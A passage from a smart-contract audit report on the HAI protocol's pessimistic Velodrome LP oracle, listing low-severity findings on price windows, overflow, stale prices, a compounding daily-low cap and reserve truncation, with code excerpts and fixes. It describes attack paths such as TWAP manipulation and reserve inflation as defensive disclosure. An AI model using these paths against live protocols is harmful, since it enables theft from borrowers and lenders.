When three-day pessimistic mode activates with an unpopulated window, the oracle returns a valid price based on a single day's low rather than the intended three-day minimum. If that initial low is inflated through TWAP or market manipulation during the first post-gap or post-enablement update, downstream collateral pricing through `OracleRelayer.updateCollateralPrice()` overvalues the LP or vault collateral. Borrowers can draw excess debt or delay liquidation until later operator updates populate the full window and lower the recorded minimum, creating a window of systemic undervaluation risk.

### Likelihood Explanation
Exploitation depends on privileged operational timing. The owner controls `setUseThreeDayLow()`, operators control `updatePrice()`, and the vulnerable state arises only during startup, immediately after enabling three-day mode, or following an operator outage that leaves day buckets unpopulated. An attacker must also manipulate the LP price during that narrow window, which is feasible for TWAP-derived one-feed pools but impractical for deep dual-feed pools. Off-chain warm-up procedures can prevent the condition entirely, making likelihood low.

### Affected Code
<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:204-208](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L204-L208), [src/contracts/oracles/PessimisticVeloSingleOracle.sol:258-264](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L258-L264), [src/contracts/oracles/PessimisticVeloSingleOracle.sol:368-428](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L368-L428), [src/contracts/oracles/PessimisticVeloSingleOracle.sol:514-531](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L514-L531)

</summary>

```solidity
  /// @notice Current day used for storing daily lows.
  /// @dev Note that this is in unix time.
  function currentDay() public view returns (uint256) {
    return block.timestamp / 1 days;
  }

... [lines 209-257 truncated]

  function getCurrentPoolPrice(bool _usePessimisticPricing) external view returns (uint256) {
    if (_usePessimisticPricing) {
      return _getAdjustedPrice(pool);
    } else {
      return _getFairReservesPricing(pool);
    }
  }

... [lines 265-367 truncated]

  /// @notice Checks current token price and saves the price if it is the day's lowest.
  /// @dev This may only be called by approved addresses; the more frequently it is called the better.
  // @param _pool LP token to update pricing for.
  function updatePrice() external {
    // don't let just anyone update deez prices
    if (!operator[msg.sender]) {
      revert NotOperator();
    }
    _updatePrice();
  }

  // internal logic to update our stored daily low pool prices
  function _updatePrice() internal {
    // get current fair reserves pricing
    uint256 currentPrice = _getFairReservesPricing(pool);

    // increment our counter whether we store the price or not
    uint256 day = currentDay();
    dailyUpdates[day] += 1;

    // store price if it's today's low
    uint256 todaysLow = dailyLow[day];
    if (todaysLow == 0 || currentPrice < todaysLow) {
      dailyLow[day] = currentPrice;
      emit RecordDailyLow(currentPrice);
    }
  }

  /* ========== HELPER VIEW FUNCTIONS ========== */

  // since this is called on every check for pricing, a potential liquidator could manipulate the price downward to liquidate a user

  // adjust our reported pool price as needed for 48-hour lows and hard upper/lower limits
  function _getAdjustedPrice(address _pool) internal view returns (uint256 adjustedPrice) {
    // start off with our standard price
    uint256 day = currentDay();

    // if we haven't updated yet today, pretend it's yesterday instead
    if (dailyUpdates[day] == 0) {
      day -= 1;
      if (dailyUpdates[day] == 0) {
        revert NoRecentPriceUpdates();
      }
    }

    // get today's low
    uint256 todaysLow = dailyLow[day];

    // get yesterday's low
    uint256 yesterdaysLow = dailyLow[day - 1];

    // calculate price based on two-day low
    adjustedPrice = todaysLow > yesterdaysLow && yesterdaysLow > 0 ? yesterdaysLow : todaysLow;

    // if using three-day low, compare again
    if (useThreeDayLow) {
      uint256 dayBeforeYesterdaysLow = dailyLow[day - 2];
      adjustedPrice =
        adjustedPrice > dayBeforeYesterdaysLow && dayBeforeYesterdaysLow > 0 ? dayBeforeYesterdaysLow : adjustedPrice;
    }
  }

... [lines 429-513 truncated]

    return newX + newY; // 18 decimals
  }

  function _stableDerivative(uint256 x0, uint256 y) internal pure returns (uint256 derivative) {
    derivative = 3 * FixedPointMathLib.mulWadDown(x0, FixedPointMathLib.mulWadDown(y, y))
      + FixedPointMathLib.mulWadDown(FixedPointMathLib.mulWadDown(x0, x0), x0);
  }

  /* ========== SETTERS ========== */

  /*
     * @notice Set whether we look back two or three days when using pessimistic pricing.
     * @dev This may only be called by owner.
     * @param _useThreeDayLow True for three day window, false for two day window.
     */
  function setUseThreeDayLow(bool _useThreeDayLow) external onlyOwner {
    useThreeDayLow = _useThreeDayLow;
    emit SetUseThreeDayLow(_useThreeDayLow);
```
</details>

  - `currentDay()`
  - `getCurrentPoolPrice()`
  - `_getAdjustedPrice()`
  - `_updatePrice()`
  - `updatePrice()`
  - `setUseThreeDayLow()`
  - `dailyLow`
  - `dailyUpdates`
  - `useThreeDayLow`

### Recommendation
Modify `_getAdjustedPrice()` to require all day buckets in the configured window to have nonzero `dailyUpdates` before returning a valid price. When `useThreeDayLow` is true, verify that `dailyUpdates[day - 1] > 0` and `dailyUpdates[day - 2] > 0` in addition to the anchor day check. If any required day is missing, revert with a distinct error indicating the window is still warming up, allowing downstream consumers to detect the not-ready state.

Extend `setUseThreeDayLow()` to reset or mark the window as warming up when transitioning from two-day to three-day mode. Consider storing the timestamp of each `dailyLow` update and enforcing minimum elapsed-time requirements between observations to ensure the intended multi-day manipulation resistance is achieved. For deployments that rely on off-chain warm-up procedures, expose a view function indicating whether the configured window is fully populated to support safer integration patterns.

Trade-offs include additional gas overhead for the warm-up checks and the need for integrations to handle the not-ready state gracefully, either by delaying collateral enablement or by maintaining fallback pricing sources until the window is ready.

<a id="l-10-overflow-sized-pool-reserves-can-brick-velo-lp-oracle-updates"></a>

## <span style="color:#3b82f6; font-weight:700;">L-10</span> Overflow-sized pool reserves can brick Velo LP oracle updates

Status: <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span>

Severity: <span style="color:#3b82f6; font-weight:600;">Low</span> ≈ Impact: <span style="color:#eab308; font-weight:600;">Medium</span> × Likelihood: <span style="color:#3b82f6; font-weight:600;">Low</span>

### Summary
Large reserve magnitudes in a Velodrome pool can trigger checked arithmetic overflow in the oracle's normalization and geometric mean calculations, causing all price reads and operator updates to revert. This blocks fresh pessimistic-low recording and may prevent downstream systems from pricing or liquidating positions backed by the affected LP collateral.

### Description
`PessimisticVeloSingleOracle` normalizes pool reserves to 18-decimal precision using checked multiplication before division (`src/contracts/oracles/PessimisticVeloSingleOracle.sol:437-438`). For volatile pools, the oracle then computes a geometric mean by multiplying the two normalized reserves and calling `sqrt()` on the product. Solidity 0.8 checked arithmetic reverts if either `reserve * 1e18` overflows before the division, or if the product `reserve0 * reserve1` exceeds `type(uint256).max`.

For an 18-decimal token, a raw reserve above approximately `type(uint256).max / 1e18` overflows during normalization. Even below that per-reserve threshold, the volatile fair-reserve formula multiplies the two normalized reserves together, so reserves whose product approaches the 256-bit limit also revert. Because Velodrome pools allow permissionless reserve increases through token transfers followed by synchronization or through normal minting and swapping, an attacker who can cheaply acquire or mint a huge amount of one pool token can donate it to the pool and force the reserve state into the overflow range.

The revert occurs in `_getFairReservesPricing()`, which is called by `getCurrentPoolPrice(false)`, `getCurrentVaultPriceV2(false)`, `getCurrentVaultPriceV3(false)`, and the operator-only `updatePrice()` function. Once the overflow state is reached, no current-price reads return successfully, and operators cannot call `updatePrice()` to record new daily lows. Downstream consumers relying on `getCurrentPoolPrice(true)` may continue to use stored `dailyLow` values within the configured window, but once those lows become stale or fall out of the recent-low period, any system depending on fresh collateral pricing for that LP cannot refresh its price or trigger liquidations.

This scenario is not practical against established Optimism pools with bounded-supply blue-chip assets, but becomes exploitable if governance or deployment decisions accept a Velodrome pool containing an attacker-mintable or extremely high-supply cheap token. In such an edge case, the attacker can inflate reserves to trigger the overflow without relying on any Chainlink failure or exotic external oracle state.

### Impact Explanation
The oracle itself does not custody funds, but an affected collateral integration loses access to usable LP pricing. Current-price readers revert immediately, and operator `updatePrice()` calls revert before recording daily lows. Existing pessimistic readers may continue from stored `dailyLow` values for the configured recent-low window, but once fresh lows cannot be recorded, downstream relayers and liquidation flows that depend on `getCurrentPoolPrice(true)` will revert or operate on stale collateral state for that listed LP. This can delay or prevent timely liquidations of underwater positions, allowing bad debt or stale collateral accounting to accumulate.

### Likelihood Explanation
The overflow path is reachable after deployment through pool reserve state changes, but practical exploitation requires a permissioned or governance decision to list a Velodrome pool whose reserves can be driven to enormous uint256 values, most plausibly because one token is attacker-mintable or has an extremely large cheap supply. This is not realistic for typical blue-chip Optimism pools with bounded supplies, and no provided live configuration proves such a pool is accepted.

### Affected Code
<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:431-452](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L431-L452)

</summary>

```solidity
  function _getFairReservesPricing(address _pool) internal view returns (uint256 fairReservesPricing) {
    // get what we need to calculate our reserves and pricing
    IVeloPool poolContract = IVeloPool(_pool);
    (uint256 reserve0, uint256 reserve1,) = poolContract.getReserves();

    // make sure our reserves are normalized to 18 decimals (looking at you, USDC)
    reserve0 = (reserve0 * DECIMALS) / decimals0;
    reserve1 = (reserve1 * DECIMALS) / decimals1;

    // pull our prices
    (uint256 price0, uint256 price1) = getTokenPrices();

    if (stable) {
      fairReservesPricing =
        _calculate_stable_lp_token_price(poolContract.totalSupply(), price0, price1, reserve0, reserve1, 8);
    } else {
      uint256 k = FixedPointMathLib.sqrt(reserve0 * reserve1); // xy = k, p0r0' = p1r1', this is in 1e18
      uint256 p = FixedPointMathLib.sqrt(price0 * 1e16 * price1); // boost this to 1e16 to give us more precision

      // we want k and total supply to have same number of decimals so price has decimals of chainlink oracle
      fairReservesPricing = (2 * p * k) / (1e8 * poolContract.totalSupply());
    }
```
</details>

  - `_getFairReservesPricing()`

<details>
<summary>

[src/libraries/FixedPointMathLib.sol:181-244](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/libraries/FixedPointMathLib.sol#L181-L244)

</summary>

```solidity
  function sqrt(uint256 x) internal pure returns (uint256 z) {
    /// @solidity memory-safe-assembly
    assembly {
      let y := x // We start y at x, which will help us make our initial estimate.

      z := 181 // The "correct" value is 1, but this saves a multiplication later.

      // This segment is to get a reasonable initial estimate for the Babylonian method. With a bad
      // start, the correct # of bits increases ~linearly each iteration instead of ~quadratically.

      // We check y >= 2^(k + 8) but shift right by k bits
      // each branch to ensure that if x >= 256, then y >= 256.
      if iszero(lt(y, 0x10000000000000000000000000000000000)) {
        y := shr(128, y)
        z := shl(64, z)
      }
      if iszero(lt(y, 0x1000000000000000000)) {
        y := shr(64, y)
        z := shl(32, z)
      }
      if iszero(lt(y, 0x10000000000)) {
        y := shr(32, y)
        z := shl(16, z)
      }
      if iszero(lt(y, 0x1000000)) {
        y := shr(16, y)
        z := shl(8, z)
      }

      // Goal was to get z*z*y within a small factor of x. More iterations could
      // get y in a tighter range. Currently, we will have y in [256, 256*2^16).
      // We ensured y >= 256 so that the relative difference between y and y+1 is small.
      // That's not possible if x < 256 but we can just verify those cases exhaustively.

      // Now, z*z*y <= x < z*z*(y+1), and y <= 2^(16+8), and either y >= 256, or x < 256.
      // Correctness can be checked exhaustively for x < 256, so we assume y >= 256.
      // Then z*sqrt(y) is within sqrt(257)/sqrt(256) of sqrt(x), or about 20bps.

      // For s in the range [1/256, 256], the estimate f(s) = (181/1024) * (s+1) is in the range
      // (1/2.84 * sqrt(s), 2.84 * sqrt(s)), with largest error when s = 1 and when s = 256 or 1/256.

      // Since y is in [256, 256*2^16), let a = y/65536, so that a is in [1/256, 256). Then we can estimate
      // sqrt(y) using sqrt(65536) * 181/1024 * (a + 1) = 181/4 * (y + 65536)/65536 = 181 * (y + 65536)/2^18.

      // There is no overflow risk here since y < 2^136 after the first branch above.
      z := shr(18, mul(z, add(y, 65536))) // A mul() is saved from starting z at 181.

      // Given the worst case multiplicative error of 2.84 above, 7 iterations should be enough.
      z := shr(1, add(z, div(x, z)))
      z := shr(1, add(z, div(x, z)))
      z := shr(1, add(z, div(x, z)))
      z := shr(1, add(z, div(x, z)))
      z := shr(1, add(z, div(x, z)))
      z := shr(1, add(z, div(x, z)))
      z := shr(1, add(z, div(x, z)))

      // If x+1 is a perfect square, the Babylonian method cycles between
      // floor(sqrt(x)) and ceil(sqrt(x)). This statement ensures we return floor.
      // See: https://en.wikipedia.org/wiki/Integer_square_root#Using_only_integer_division
      // Since the ceil is rare, we save gas on the assignment and repeat division in the rare case.
      // If you don't care whether the floor or ceil square root is returned, you can remove this statement.
      z := sub(z, lt(div(x, z), z))
    }
  }
```
</details>

  - `sqrt()`

### Recommendation
Replace the normalization step with full-precision `mulDiv` arithmetic to avoid intermediate overflow: compute `mulDivDownFullPrecision(reserve, 1e18, decimals)` instead of `(reserve * 1e18) / decimals`. For the volatile geometric mean, compute `sqrt()` without directly multiplying the two normalized reserves. Consider using a square-root implementation that operates on a 512-bit intermediate product, or compute the square root of each reserve separately and multiply the results.

Add explicit reserve and asset eligibility checks at deployment or listing time. Define a supported-reserve cap based on the maximum realistic token supply for accepted pools, and revert during construction or pool acceptance if the current or potential reserves can exceed that cap. If a pool's reserves grow beyond the safe range at runtime, return a conservative zero price or mark the oracle invalid through a controlled circuit-breaker rather than letting arbitrary users brick all price reads through unchecked arithmetic overflow. Document that this oracle is intended only for pools with bounded-supply assets and require independent Chainlink feeds for both tokens in any volatile pool containing an untrusted or mintable asset.

<a id="l-11-pessimistic-oracle-expiry-can-leave-stale-collateral-prices-active"></a>

## <span style="color:#3b82f6; font-weight:700;">L-11</span> Pessimistic oracle expiry can leave stale collateral prices active

Status: <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span>

Severity: <span style="color:#3b82f6; font-weight:600;">Low</span> ≈ Impact: <span style="color:#eab308; font-weight:600;">Medium</span> × Likelihood: <span style="color:#3b82f6; font-weight:600;">Low</span>

### Summary
When the pessimistic Velodrome LP oracle has no approved-operator updates for more than one calendar day, the vault relayer reverts instead of returning an invalid price flag. This prevents the Oracle Relayer from executing its fail-closed branch and leaves previously stored collateral safety and liquidation prices active in the SAFE Engine, allowing borrowers to continue using stale valuations until the oracle is restored.

### Description
The `PessimisticVeloSingleOracle` maintains a rolling history of daily-low LP prices recorded by permissioned operators. `_getAdjustedPrice()` at `PessimisticVeloSingleOracle.sol:401-428` enforces a freshness requirement: if neither the current nor previous calendar day has at least one `dailyUpdates` entry, it reverts with `NoRecentPriceUpdates()`. When downstream callers invoke `getCurrentPoolPrice(true)` through the collateral pricing stack, this revert bubbles outward.

The `AbstractVeloVaultRelayer` implements `IBaseOracle.getResultWithValidity()` at line 53-56 by calling `veloLpOracle.getCurrentPoolPrice(true)` and unconditionally returning `(_totalValue, true)` on success. Because `getResultWithValidity()` does not catch the revert from the expired pessimistic oracle, the entire call chain fails when the daily-low history is stale.

In `OracleRelayer.updateCollateralPrice()` at line 120-134, the function expects `getResultWithValidity()` to return without reverting and to signal invalidity via the boolean flag. When `_hasValidValue` is false, the Oracle Relayer writes zero safety and liquidation prices to the SAFE Engine. However, when the vault relayer reverts, this invalid-price branch is never reached, and the SAFE Engine retains the last successfully written prices.

If an approved operator fails to call `updatePrice()` for longer than one calendar day, the previously stored collateral prices remain available for borrowing and collateral valuation. Borrowers can draw debt or withdraw collateral against valuations that the current oracle cannot validate, and undercollateralized positions that should trigger liquidation may persist.

### Impact Explanation
When the pessimistic LP oracle expires, the protocol can continue using the last stored collateral safety and liquidation prices. If that stale value overprices the collateral relative to current market conditions, borrowers may draw additional debt or withdraw collateral against an oracle value that should be marked invalid. This creates bounded bad-debt risk for the affected collateral type, as positions that should no longer be considered safe remain active until the operator restores daily-low updates. The fail-open behavior contradicts the intended design of the Oracle Relayer's invalid-price handling, which would otherwise set safety and liquidation prices to zero and prevent further borrowing.

### Likelihood Explanation
The stale-price state depends on a permissioned oracle-update outage lasting longer than one calendar day. Public borrowers cannot directly create this gap; they can only exploit it opportunistically after an operational failure by approved operators. Redundant operator deployments, monitoring infrastructure, or governance intervention to disable the affected collateral type are effective practical mitigations.

### Affected Code
<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:258-264](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L258-L264), [src/contracts/oracles/PessimisticVeloSingleOracle.sol:401-428](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L401-L428)

</summary>

```solidity
  function getCurrentPoolPrice(bool _usePessimisticPricing) external view returns (uint256) {
    if (_usePessimisticPricing) {
      return _getAdjustedPrice(pool);
    } else {
      return _getFairReservesPricing(pool);
    }
  }

... [lines 265-400 truncated]

  function _getAdjustedPrice(address _pool) internal view returns (uint256 adjustedPrice) {
    // start off with our standard price
    uint256 day = currentDay();

    // if we haven't updated yet today, pretend it's yesterday instead
    if (dailyUpdates[day] == 0) {
      day -= 1;
      if (dailyUpdates[day] == 0) {
        revert NoRecentPriceUpdates();
      }
    }

    // get today's low
    uint256 todaysLow = dailyLow[day];

    // get yesterday's low
    uint256 yesterdaysLow = dailyLow[day - 1];

    // calculate price based on two-day low
    adjustedPrice = todaysLow > yesterdaysLow && yesterdaysLow > 0 ? yesterdaysLow : todaysLow;

    // if using three-day low, compare again
    if (useThreeDayLow) {
      uint256 dayBeforeYesterdaysLow = dailyLow[day - 2];
      adjustedPrice =
        adjustedPrice > dayBeforeYesterdaysLow && dayBeforeYesterdaysLow > 0 ? dayBeforeYesterdaysLow : adjustedPrice;
    }
  }
```
</details>

  - `getCurrentPoolPrice()`
  - `_getAdjustedPrice()`
  - `dailyUpdates`
  - `dailyLow`

<details>
<summary>

[src/contracts/oracles/AbstractVeloVaultRelayer.sol:53-80](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/oracles/AbstractVeloVaultRelayer.sol#L53-L80)

</summary>

```solidity
  function getResultWithValidity() external view returns (uint256 _result, bool _validity) {
    uint256 _totalValue = _getPriceValue();

    return (_totalValue, true);
  }
  /// @inheritdoc IBaseOracle

  function read() external view returns (uint256 _result) {
    return _getPriceValue();
  }

  function _getPriceValue() internal view returns (uint256 _combinedPriceValue) {
    // 1 yvToken or mooToken
    uint256 _baseTokenBalance = 1_000_000_000_000_000_000;

    // # of velo LP tokens in 1 yvToken
    uint256 _veloLpBalance = _baseTokenBalance.wmul(_getPricePerFullShare());

    // price of 1 velo LP token in chainlink price decimals (8)
    uint256 _veloLpPrice = veloLpOracle.getCurrentPoolPrice(true);

    uint256 _price = (_veloLpBalance * _veloLpPrice) / 1e8;

    if (_price == 0) {
      revert AbstractVeloVaultRelayer_ZeroPrice();
    }

    return _price;
```
</details>

  - `getResultWithValidity()`
  - `_getPriceValue()`

<details>
<summary>

[src/contracts/OracleRelayer.sol:120-134](https://github.com/hai-on-op/core/blob/58720af2a39838ab983435be8b05eecb1b59d4d7/src/contracts/OracleRelayer.sol#L120-L134)

</summary>

```solidity
  /// @inheritdoc IOracleRelayer
  function updateCollateralPrice(bytes32 _cType) external whenEnabled {
    (uint256 _priceFeedValue, bool _hasValidValue) = _cParams[_cType].oracle.getResultWithValidity();
    uint256 _updatedRedemptionPrice = _getRedemptionPrice();

    uint256 _safetyPrice =
      _hasValidValue ? (_priceFeedValue * 1e9).rdiv(_updatedRedemptionPrice).rdiv(_cParams[_cType].safetyCRatio) : 0;

    uint256 _liquidationPrice = _hasValidValue
      ? (_priceFeedValue * 1e9).rdiv(_updatedRedemptionPrice).rdiv(_cParams[_cType].liquidationCRatio)
      : 0;

    safeEngine.updateCollateralPrice(_cType, _safetyPrice, _liquidationPrice);
    emit UpdateCollateralPrice(_cType, _priceFeedValue, _safetyPrice, _liquidationPrice);
  }
```
</details>

  - `updateCollateralPrice()`

### Recommendation
Add a non-reverting freshness-aware interface to the pessimistic oracle that signals invalidity without throwing. The vault relayer's `getResultWithValidity()` should catch any failure from the underlying LP oracle and return `(0, false)` when the daily-low history is expired or the price is otherwise unavailable. This allows the Oracle Relayer's existing invalid-price branch to execute and write zero safety and liquidation prices to the SAFE Engine, converting oracle-liveness failures into fail-closed collateral states.

One approach is to introduce a dedicated `getCurrentPoolPriceWithValidity()` method on `PessimisticVeloSingleOracle` that returns a `(price, valid)` tuple without reverting, while keeping the existing `read()` and `getCurrentPoolPrice()` functions as revert-on-invalid for callers that want that behavior. The vault relayer can then call this new method and propagate the validity flag correctly:

```solidity
function getResultWithValidity() external view returns (uint256 _result, bool _validity) {
    try veloLpOracle.getCurrentPoolPriceWithValidity(true) returns (uint256 _price, bool _valid) {
        if (!_valid || _price == 0) {
            return (0, false);
        }
        uint256 _totalValue = _computeTotalValue(_price);
        return (_totalValue, true);
    } catch {
        return (0, false);
    }
}
```

This ensures that oracle expiry, stale daily lows, or other price-unavailability conditions are communicated to the Oracle Relayer through the validity flag rather than through reverts, enabling the intended fail-closed behavior for collateral pricing.

<a id="l-12-single-feed-daily-low-cap-can-ratchet-below-the-intended-per-day-20-bound"></a>

## <span style="color:#3b82f6; font-weight:700;">L-12</span> Single-feed daily-low cap can ratchet below the intended per-day 20% bound

Status: <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span>

This finding was identified in the upstream commit 8f948fd3 in review [919d6424](/scans/919d6424-5eef-4929-b222-54c88701384c?finding=79c905f0-dd9c-4aea-a94d-d9065342f513)

Severity: <span style="color:#3b82f6; font-weight:600;">Low</span> ≈ Impact: <span style="color:#eab308; font-weight:600;">Medium</span> × Likelihood: <span style="color:#3b82f6; font-weight:600;">Low</span>

### Summary
In volatile pools with one Chainlink feed, `PessimisticVeloSingleOracle` enforces a 20% maximum decrease on cached daily-low prices. The validation compares each new update against the current day's evolving low rather than a fixed daily reference, allowing multiple honest keeper updates in the same day to compound the drop. An attacker manipulating the pool TWAP around routine operator calls can ratchet the cached pessimistic price far below the intended day-over-day floor, undervaluing collateral for liquidation and borrowing calculations.

### Description
`PessimisticVeloSingleOracle` stores daily low LP prices for volatile single-feed Velodrome pools in `dailyLow[day]`. When the missing token price is derived from the pool's TWAP, `_validateSingleFeedDailyLowDecrease()` checks that each new daily low does not fall more than 20% below a reference price. The function sets `referencePrice = _todaysLow` whenever `_todaysLow > 0`, falling back to `dailyLow[_day - 1]` only on the first update of a new day.

In `_updatePrice()`, the stored `dailyLow[day]` is overwritten if `currentPrice` is lower than the existing cached value and passes validation. Because the reference switches to the same-day low after the first update, each subsequent accepted update measures its 20% floor against the already-reduced `dailyLow[day]` instead of the previous valid day's value. Repeated updates compound: two updates yield `0.64x`, four updates `0.4096x`, and eight updates `0.1678x` of the starting reference.

Downstream relayers call `veloLpOracle.getCurrentPoolPrice(true)` through `getResultWithValidity()` and `read()`, consuming the ratcheted cached low as the pessimistic collateral price for the remainder of the current day and the following 2-day or 3-day window. An attacker who depresses the TWAP around multiple honest keeper calls in the same day can push the stored daily low well beyond the documented 20% day-over-day limit, defeating the safeguard that `MAX_SINGLE_FEED_DAILY_LOW_DECREASE_BPS` was designed to enforce.

### Impact Explanation
For live volatile single-feed Velodrome LPs, an attacker who repeatedly distorts the pool TWAP around authorized `updatePrice()` calls can drive the cached pessimistic LP price materially below the intended 20% day-over-day floor. The undervalued price flows into oracle and auction systems for the rest of that day and the following one or two days, reducing borrowing power and potentially triggering unfair liquidations or underpriced collateral auctions for affected users.

### Likelihood Explanation
Exploitation requires a volatile pool with exactly one Chainlink feed, operators calling the permissioned `updatePrice()` more than once per day, and sustained or refreshed TWAP manipulation across multiple update windows. These conditions are plausible in thinner pools but materially constrain exploitability.

### Affected Code
<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:440-459](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L440-L459), [src/contracts/oracles/PessimisticVeloSingleOracle.sol:617-633](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L617-L633)

</summary>

```solidity
  function _updatePrice() internal {
    // get current fair reserves pricing
    uint256 currentPrice = _getFairReservesPricing(pool);
    if (currentPrice == 0) {
      revert InvalidLpPrice();
    }

    // increment our counter whether we store the price or not
    uint256 day = currentDay();
    bool isFirstUpdate = dailyUpdates[day] == 0;
    dailyUpdates[day] += 1;
    lastPriceUpdateTime = block.timestamp;

    // store price if it's today's low
    uint256 todaysLow = dailyLow[day];
    if (isFirstUpdate || currentPrice < todaysLow) {
      _validateSingleFeedDailyLowDecrease(currentPrice, day, todaysLow);
      dailyLow[day] = currentPrice;
      emit RecordDailyLow(currentPrice);
    }

... [lines 460-616 truncated]

  function _validateSingleFeedDailyLowDecrease(uint256 _currentPrice, uint256 _day, uint256 _todaysLow) internal view {
    if (stable || !_isSingleFeed()) return;

    uint256 referencePrice;
    if (_todaysLow > 0) {
      referencePrice = _todaysLow;
    } else if (_day > 0 && _hasValidDailyLow(_day - 1)) {
      referencePrice = dailyLow[_day - 1];
    }

    if (referencePrice == 0) return;

    uint256 minimumPrice =
      FixedPointMathLib.mulDivDownFullPrecision(referencePrice, BPS - MAX_SINGLE_FEED_DAILY_LOW_DECREASE_BPS, BPS);
    if (_currentPrice < minimumPrice) {
      revert SingleFeedDailyLowDecreaseTooLarge();
    }
```
</details>

  - `_updatePrice()`
  - `_validateSingleFeedDailyLowDecrease()`
  - `dailyLow`
  - `dailyUpdates`

<details>
<summary>

[src/contracts/oracles/AbstractVeloVaultRelayer.sol:58-69](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/oracles/AbstractVeloVaultRelayer.sol#L58-L69)

</summary>

```solidity
    symbol = _symbol;
  }

  /// @inheritdoc IBaseOracle
  function getResultWithValidity() external view returns (uint256 _result, bool _validity) {
    try veloLpOracle.getCurrentPoolPrice(true) returns (uint256 _veloLpPrice) {
      if (_veloLpPrice == 0) return (0, false);

      _result = _calculatePriceValue(_veloLpPrice);
      _validity = _result > 0;
    } catch {
      return (0, false);
```
</details>

  - `getResultWithValidity()`
  - `read()`

### Recommendation
Anchor the maximum decrease to a fixed daily reference instead of the evolving same-day low. On the first update of a new day, capture and store the previous valid day's low as the reference for all validation checks that day. Enforce the 20% floor against this fixed reference for every update that same day:

```solidity
uint256 minimumPrice = 
  FixedPointMathLib.mulDivDownFullPrecision(
    dailyLow[_day - 1], 
    BPS - MAX_SINGLE_FEED_DAILY_LOW_DECREASE_BPS, 
    BPS
  );
if (_currentPrice < minimumPrice) {
  revert SingleFeedDailyLowDecreaseTooLarge();
}
```

This ensures the total cached daily-low move for a single-feed pool cannot exceed the configured 20% bound, regardless of how many keeper updates occur in the same day.

<a id="l-13-volatile-reserve-scaling-can-zero-a-nonzero-lp-price-and-stale-the-pessimistic-oracle"></a>

## <span style="color:#3b82f6; font-weight:700;">L-13</span> Volatile reserve scaling can zero a nonzero LP price and stale the pessimistic oracle

Status: <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span>

This finding was identified in the upstream commit 8f948fd3 in review [919d6424](/scans/919d6424-5eef-4929-b222-54c88701384c?finding=9f1b9400-4396-434c-bfee-020413bb20ba)

Severity: <span style="color:#3b82f6; font-weight:600;">Low</span> ≈ Impact: <span style="color:#eab308; font-weight:600;">Medium</span> × Likelihood: <span style="color:#3b82f6; font-weight:600;">Low</span>

### Summary
The volatile pool geometric mean calculation in `_getVolatileGeometricMean()` applies reserve downscaling when the maximum normalized reserve exceeds `1e27`, but floor division can truncate a positive reserve to zero if it falls below the scale factor. This causes `_getFairReservesPricing()` to return zero for a pool with valid nonzero reserves, blocking `updatePrice()` and eventually causing pessimistic price reads to revert with `PessimisticPriceStale()`.

### Description
The `_getVolatileGeometricMean()` function at `src/contracts/oracles/PessimisticVeloSingleOracle.sol:592-603` computes the geometric mean of two normalized reserves for volatile pools. To prevent overflow when reserves are large, the implementation checks if the maximum reserve exceeds `VOLATILE_GEOMEAN_SCALE_LIMIT` (1e27) and scales both reserves down by `scale = ceil(maxReserve / 1e27)` using floor division:

```solidity
uint256 scaledReserve0 = _reserve0 / scale;
uint256 scaledReserve1 = _reserve1 / scale;
```

When the smaller reserve is nonzero but less than the scale factor, floor division truncates it to zero. The function then returns zero because `scaledReserve0 == 0 || scaledReserve1 == 0`. For example, with normalized reserves `(1e36, 1)`, `scale` becomes `1e9`, and `1 / 1e9` evaluates to zero in integer arithmetic despite the original reserve being positive.

`_getFairReservesPricing()` propagates this zero value as `k` into the volatile LP price calculation. The computed `fairReservesPricing` becomes zero, and `_updatePrice()` reverts with `InvalidLpPrice()` before updating `dailyLow`, `dailyUpdates`, or `lastPriceUpdateTime`. Because `_getAdjustedPrice()` requires `block.timestamp - lastPriceUpdateTime <= maxPessimisticPriceAge`, repeated failed updates prevent the pessimistic oracle from refreshing. Once the staleness window expires, `getCurrentPoolPrice(true)` reverts with `PessimisticPriceStale()`, making the oracle unusable for downstream collateral valuation.

The scaling logic applies to any reserve pair where `maxReserve > 1e27` regardless of whether the product `reserve0 * reserve1` would actually overflow in `uint256` arithmetic. This means pools with reserves that safely fit within 256 bits can still trigger the zero-truncation path if one reserve is large enough and the other is small enough.

### Impact Explanation
